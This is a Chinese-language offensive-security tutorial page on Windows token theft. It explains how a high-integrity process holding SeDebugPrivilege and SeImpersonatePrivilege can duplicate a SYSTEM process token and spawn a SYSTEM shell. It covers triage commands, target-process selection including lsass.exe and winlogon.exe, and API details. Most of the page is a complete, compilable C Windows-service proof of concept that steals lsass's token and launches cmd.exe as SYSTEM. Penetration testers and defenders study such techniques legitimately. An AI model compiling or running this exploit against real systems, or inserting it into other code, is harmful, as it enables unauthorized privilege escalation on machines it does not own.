# <span class="translation-source-anchor" id="sedebug--seimpersonate---copy-token"></span>SeDebug + SeImpersonate - 复制令牌

{{#include ../../banners/hacktricks-training.md}}

本页介绍**手动窃取令牌**这一变体：已具备**高完整性**级别的上下文拥有 **`SeDebugPrivilege`** 和 **`SeImpersonatePrivilege`**，随后打开一个合适的**SYSTEM**进程， **复制其令牌**，并使用该令牌**启动新进程**。

如果你只需要从具有特权的管理员进程中快速获取 `SYSTEM` shell，也请参阅：

{{#ref}}
seimpersonate-from-high-to-system.md
{{#endref}}

如果你**没有**可用的进程句柄路径，但拥有 **`SeImpersonatePrivilege`**，通常使用**命名管道 / Potato**途径会更简单：

{{#ref}}
named-pipe-client-impersonation.md
{{#endref}}

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

## <span class="translation-source-anchor" id="quick-triage"></span>快速排查

尝试复制令牌之前，请确认当前进程已处于合适的上下文中：

```cmd
whoami /groups | findstr /i "high mandatory"
whoami /priv | findstr /i "SeDebugPrivilege SeImpersonatePrivilege"
```

Notes:

- **`SeDebugPrivilege`** 可让你打开许多**未受保护**的 SYSTEM 进程，即使它们的 DACL 通常会阻止你。
- **`SeImpersonatePrivilege`** 则使后续使用 **`CreateProcessWithTokenW`** 成为可行方案。
- 如果复制令牌的途径只能让你获得权限较弱或经过筛选的 SYSTEM 令牌，就从**其他 SYSTEM 进程**窃取令牌。

## <span class="translation-source-anchor" id="pick-the-target-process-carefully"></span>谨慎选择目标进程

该技术通常以 **`lsass.exe`** 为例，但在现代 Windows 系统中，它往往是**错误的目标**：

- 如果启用了**LSA 保护 / RunAsPPL**，**`lsass.exe`** 就会受到保护，即使普通管理员进程拥有 `SeDebugPrivilege`，仍无法打开它。<sup>[[2]](#references)</sup>
- 优先选择**非 PPL 的 SYSTEM 进程**，例如 **`winlogon.exe`**、**`wininit.exe`**、**`services.exe`**，或较早启动的 **`svchost.exe`** 实例。
- **受保护进程**以及某些特殊进程（例如 **`System`** 或 **`csrss.exe`**）并非此技术切实可行的用户模式目标。
- 使用以提升权限运行的 **Process Hacker / Process Explorer**，在复制目标令牌之前，确认其确实拥有你需要的权限。

## <span class="translation-source-anchor" id="api-details-that-matter-in-practice"></span>实践中需要注意的 API 细节

许多公开的 PoC 会请求 **`PROCESS_ALL_ACCESS`** 和 **`TOKEN_ALL_ACCESS`**，但这会引入不必要的干扰。实际上：

- 仅使用所需权限打开目标进程（通常为 **`PROCESS_QUERY_INFORMATION`** 或 **`PROCESS_QUERY_LIMITED_INFORMATION`**）。
- 使用创建进程所需的权限打开令牌：**`TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY`**。
- 使用 **`DuplicateTokenEx(..., TokenPrimary, ...)`** 创建**主令牌**；仅有模拟令牌不足以创建新进程。
- 如果 **`CreateProcessWithTokenW`** 返回错误 **`1314`**，请改用 **`CreateProcessAsUserW`**。
- 如果从**服务 / 会话 0**启动，请记住，**`CreateProcessWithTokenW`** 会让子进程留在**调用方的会话**中。如果需要可见的桌面外壳，请使用 **`CreateProcessAsUserW`**，并将令牌移至所需的会话。<sup>[[1]](#references)</sup>

简要的现代流程如下：

```c
HANDLE hp = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
HANDLE hTok = NULL, hDup = NULL;
OpenProcessToken(hp, TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY, &hTok);
DuplicateTokenEx(hTok, MAXIMUM_ALLOWED, NULL,
                 SecurityImpersonation, TokenPrimary, &hDup);
CreateProcessWithTokenW(hDup, LOGON_WITH_PROFILE,
                        L"C:\\Windows\\System32\\cmd.exe",
                        NULL, 0, NULL, NULL, &si, &pi);
```

## <span class="translation-source-anchor" id="full-service-poc"></span>完整服务 PoC

以下代码**利用 `SeDebugPrivilege` 和 `SeImpersonatePrivilege` 权限**，从一个**以 SYSTEM 身份运行**且拥有**所有令牌权限**的进程复制令牌。在这种情况下，可以将代码编译为并用作**Windows 服务二进制文件**，以验证该原语是否有效。<sup>[[3]](#references)</sup>

**发生权限提升的代码**主要位于 **`Exploit`** 函数中。在该函数中可以看到，代码会查找 **`lsass.exe`**，**复制其令牌**，最后使用该令牌启动一个新的 **`cmd.exe`**，并赋予它复制来的令牌所具有的所有权限。

在较新的主机上，通常需要将 **`lsass.exe`** 替换为另一个**非 PPL 的 SYSTEM 进程**，例如 **`winlogon.exe`**、**`wininit.exe`** 或 **`services.exe`**。

其他以 SYSTEM 身份运行且拥有全部或大部分令牌权限的进程包括：**`services.exe`**、**`svchost.exe`**（其中一些最先启动的实例）、**`wininit.exe`**、**`csrss.exe`**…… 请记住，通常**无法从受保护的进程复制令牌**。

```c
// From https://cboard.cprogramming.com/windows-programming/106768-running-my-program-service.html
#include <windows.h>
#include <tlhelp32.h>
#include <tchar.h>
#pragma comment (lib, "advapi32")

TCHAR* serviceName = TEXT("TokenDanceSrv");
SERVICE_STATUS serviceStatus;
SERVICE_STATUS_HANDLE serviceStatusHandle = 0;
HANDLE stopServiceEvent = 0;

//This function will find the pid of a process by name
int FindTarget(const char *procname) {

	HANDLE hProcSnap;
	PROCESSENTRY32 pe32;
	int pid = 0;

	hProcSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
	if (INVALID_HANDLE_VALUE == hProcSnap) return 0;

	pe32.dwSize = sizeof(PROCESSENTRY32);

	if (!Process32First(hProcSnap, &pe32)) {
			CloseHandle(hProcSnap);
			return 0;
	}

	while (Process32Next(hProcSnap, &pe32)) {
			if (lstrcmpiA(procname, pe32.szExeFile) == 0) {
					pid = pe32.th32ProcessID;
					break;
			}
		}

	CloseHandle(hProcSnap);

	return pid;
}


int Exploit(void) {

    HANDLE hSystemToken, hSystemProcess;
	HANDLE dupSystemToken = NULL;
    HANDLE hProcess, hThread;
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
	int pid = 0;


    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    ZeroMemory(&pi, sizeof(pi));

	// open high privileged process
	if ( pid = FindTarget("lsass.exe") )
		hSystemProcess = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
	else
		return -1;

	// extract high privileged token
    if (!OpenProcessToken(hSystemProcess, TOKEN_ALL_ACCESS, &hSystemToken)) {
        CloseHandle(hSystemProcess);
        return -1;
    }

	// make a copy of a token
	DuplicateTokenEx(hSystemToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &dupSystemToken);

	// and spawn a new process with higher privs
    CreateProcessAsUserA(dupSystemToken, "C:\\windows\\system32\\cmd.exe",
						NULL, NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi);

    return 0;
}


void WINAPI ServiceControlHandler( DWORD controlCode ) {
	switch ( controlCode ) {
		case SERVICE_CONTROL_SHUTDOWN:
		case SERVICE_CONTROL_STOP:
			serviceStatus.dwCurrentState = SERVICE_STOP_PENDING;
			SetServiceStatus( serviceStatusHandle, &serviceStatus );

			SetEvent( stopServiceEvent );
			return;

		case SERVICE_CONTROL_PAUSE:
			break;

		case SERVICE_CONTROL_CONTINUE:
			break;

		case SERVICE_CONTROL_INTERROGATE:
			break;

		default:
			break;
	}
	SetServiceStatus( serviceStatusHandle, &serviceStatus );
}

void WINAPI ServiceMain( DWORD argc, TCHAR* argv[] ) {
	// initialise service status
	serviceStatus.dwServiceType = SERVICE_WIN32;
	serviceStatus.dwCurrentState = SERVICE_STOPPED;
	serviceStatus.dwControlsAccepted = 0;
	serviceStatus.dwWin32ExitCode = NO_ERROR;
	serviceStatus.dwServiceSpecificExitCode = NO_ERROR;
	serviceStatus.dwCheckPoint = 0;
	serviceStatus.dwWaitHint = 0;

	serviceStatusHandle = RegisterServiceCtrlHandler( serviceName, ServiceControlHandler );

	if ( serviceStatusHandle ) {
		// service is starting
		serviceStatus.dwCurrentState = SERVICE_START_PENDING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		// do initialisation here
		stopServiceEvent = CreateEvent( 0, FALSE, FALSE, 0 );

		// running
		serviceStatus.dwControlsAccepted |= (SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN);
		serviceStatus.dwCurrentState = SERVICE_RUNNING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		Exploit();
		WaitForSingleObject( stopServiceEvent, -1 );

		// service was stopped
		serviceStatus.dwCurrentState = SERVICE_STOP_PENDING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		// do cleanup here
		CloseHandle( stopServiceEvent );
		stopServiceEvent = 0;

		// service is now stopped
		serviceStatus.dwControlsAccepted &= ~(SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN);
		serviceStatus.dwCurrentState = SERVICE_STOPPED;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );
	}
}


void InstallService() {
	SC_HANDLE serviceControlManager = OpenSCManager( 0, 0, SC_MANAGER_CREATE_SERVICE );

	if ( serviceControlManager ) {
		TCHAR path[ _MAX_PATH + 1 ];
		if ( GetModuleFileName( 0, path, sizeof(path)/sizeof(path[0]) ) > 0 ) {
			SC_HANDLE service = CreateService( serviceControlManager,
							serviceName, serviceName,
							SERVICE_ALL_ACCESS, SERVICE_WIN32_OWN_PROCESS,
							SERVICE_AUTO_START, SERVICE_ERROR_IGNORE, path,
							0, 0, 0, 0, 0 );
			if ( service )
				CloseServiceHandle( service );
		}
		CloseServiceHandle( serviceControlManager );
	}
}

void UninstallService() {
	SC_HANDLE serviceControlManager = OpenSCManager( 0, 0, SC_MANAGER_CONNECT );

	if ( serviceControlManager ) {
		SC_HANDLE service = OpenService( serviceControlManager,
			serviceName, SERVICE_QUERY_STATUS | DELETE );
		if ( service ) {
			SERVICE_STATUS serviceStatus;
			if ( QueryServiceStatus( service, &serviceStatus ) ) {
				if ( serviceStatus.dwCurrentState == SERVICE_STOPPED )
					DeleteService( service );
			}
			CloseServiceHandle( service );
		}
		CloseServiceHandle( serviceControlManager );
	}
}

int _tmain( int argc, TCHAR* argv[] )
{
	if ( argc > 1 && lstrcmpi( argv[1], TEXT("install") ) == 0 ) {
		InstallService();
	}
	else if ( argc > 1 && lstrcmpi( argv[1], TEXT("uninstall") ) == 0 ) {
		UninstallService();
	}
	else  {
		SERVICE_TABLE_ENTRY serviceTable[] = {
			{ serviceName, ServiceMain },
			{ 0, 0 }
		};

		StartServiceCtrlDispatcher( serviceTable );
	}

	return 0;
}
```

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [CreateProcessWithTokenW 函数（Microsoft Learn）](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw)
- [2] [配置附加的 LSA 保护（Microsoft Learn）](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/configuring-additional-lsa-protection)
- [3] [将我的程序作为服务运行（cboard.cprogramming.com）——PoC 使用的 Windows 服务框架](https://cboard.cprogramming.com/windows-programming/106768-running-my-program-service.html)

{{#include ../../banners/hacktricks-training.md}}
